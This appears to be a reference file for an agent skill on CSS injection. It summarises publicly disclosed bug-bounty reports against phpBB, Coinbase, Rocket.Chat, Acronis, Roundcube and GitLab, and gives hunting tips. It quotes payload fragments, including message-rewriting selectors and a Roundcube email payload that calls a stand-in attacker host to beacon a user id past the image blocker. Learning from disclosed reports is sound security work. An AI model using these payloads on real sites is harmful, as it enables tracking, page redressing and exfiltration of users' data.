# css_injection: tells from disclosed reports

Reference material for the `css_injection` skill, moved out of SKILL.md unchanged.

## Tells from disclosed reports (continued)
- **BBCode to inline `style` (phpBB, #587727).** An unfiltered tag turned into a `style` attribute with quotes stripped: could not escape the attribute but `position:fixed` redressing the whole page was enough for a medium.
- **Stored CSS in the logo field (Coinbase, #315865).** `logo_url` unescaped inside a `<style>` tag; CSP blocked XSS but not CSS injection. Accepted as a finding, no bounty.
- **Chat markdown allows `<style>` (Rocket.Chat `marked`, #1401268).** `[data-username="x"] div div p{font-size:0}` + `::after{content:…}` rewrites a chosen user's messages and a fixed overlay blocks channel settings; persistent, triggers on view.
- **CSS file path from a query parameter plus an open redirect (Acronis, #1245165).** `?color_scheme=/../../PARAM` built `theme.PARAM.css`; the same-origin open redirect sent the stylesheet request to the attacker, giving full CSS injection and personal-data exfiltration. Look for any `*.css` built from a parameter.
- **Unquoted `url()` in an email body attribute (Roundcube via Nextcloud, #3590583).** `<body background="data:image/png,x);background:url(//ATT/track?uid=…">` closed the `url()` early and added a `background` property that skipped the remote-image blocker, so the email-open beacon fired with "Block remote images" on.
- **Stored CSS plus script gadgets chain to a forged POST (GitLab Jira issue title, #1533976).** HTML/CSS injection that survived DOMPurify combined with a script gadget to send an arbitrary POST as the viewer; the lesson is to treat any sanitizer-surviving markup as a stepping stone to gadgets, not an endpoint.
